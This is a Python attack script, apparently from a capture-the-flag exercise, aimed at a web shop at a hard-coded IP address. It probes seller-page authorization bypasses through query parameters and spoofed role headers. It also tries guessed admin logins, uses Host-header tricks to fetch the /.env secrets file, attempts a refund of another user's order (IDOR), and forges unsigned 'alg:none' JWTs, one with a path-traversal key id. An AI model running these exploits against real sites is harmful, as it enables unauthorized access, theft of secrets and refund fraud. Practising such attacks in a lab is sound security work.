import json, urllib.request, urllib.error, urllib.parse, re, time
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
def req(path, data=None, headers=None, method=None, timeout=25):
    h={"User-Agent":UA,"Cookie":"lsid="+lsid}
    if headers: h.update(headers)
    r=urllib.request.Request(B+path, data=data, headers=h, method=method)
    time.sleep(0.4)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp: return resp.status, resp.read().decode('utf8','replace')
    except urllib.error.HTTPError as e: return e.code, e.read().decode('utf8','replace')
    except Exception as e: return -1, str(e)
print("=== 1) seller dashboard preview tricks ===")
for q in ["?dashboard=1","?view=dashboard","?preview=1","?as=seller","?role=seller","?scope=seller","?seller=1"]:
    st,b=req("/seller"+q)
    print(q, st, "bulk-btn" in b, "manifest" in b, "apply-form" in b, len(b))
for hdr in [{"X-Scope":"seller"},{"X-Caps":"seller"},{"X-Role":"seller"},{"X-User-Scope":"seller"}]:
    st,b=req("/seller", headers=hdr)
    print(hdr, st, "bulk-btn" in b, "manifest" in b, "apply-form" in b, len(b))
print("=== 2) env key/value admin creds ===")
pairs=[("APP_ENV","production"),("SESSION_TTL","86400"),("FLAG","BYPASS_CTF{just_a_decoy_env_keep_digging}"),("production","86400"),("86400","86400"),("lumora","production")]
for u,p in pairs:
    data=urllib.parse.urlencode({"user":u,"pass":p}).encode()
    st,b=req("/api/admin/login", data=data, headers={"Content-Type":"application/x-www-form-urlencoded"}, method="POST")
    print(u,p,"->",st,b[:100])
print("=== 3) Host header /.env ===")
for host in ["lumora.internal","lumora.local","lumora","internal","localhost:8800","127.0.0.1"]:
    st,b=req("/.env", headers={"Host":host})
    print(host, st, b[:80].replace('\n',' '))
print("=== 4) IDOR refund other's order ===")
st,b=req("/api/refund", data=json.dumps({"orderId":"cd990566142c"}).encode(), headers={"Content-Type":"application/json"}, method="POST")
print("refund agent90x order as agent90z ->", st, b[:150])
st,b=req("/account"); m=re.search(r'id="wallet">\$(\d+)', b); print("agent90z wallet now", m.group(1) if m else "?")
print("=== 5) JWT sig shapes ===")
import base64
def b64(x): return base64.urlsafe_b64encode(x).rstrip(b'=').decode()
hdr=b64(json.dumps({"alg":"none","typ":"JWT"}).encode()); pay=b64(json.dumps({"store":1,"updates":[]}).encode())
for sig in [hdr+"."+pay+".", b64(json.dumps({"alg":"none","kid":"../../.env"}).encode())+"."+pay+".", "a.b.c"]:
    body=json.dumps({"manifest":"{}","sig":sig}).encode()
    st,b=req("/api/seller/bulk", data=body, headers={"Content-Type":"application/json"}, method="POST")
    print(sig[:30], "->", st, b[:100])
print("done")
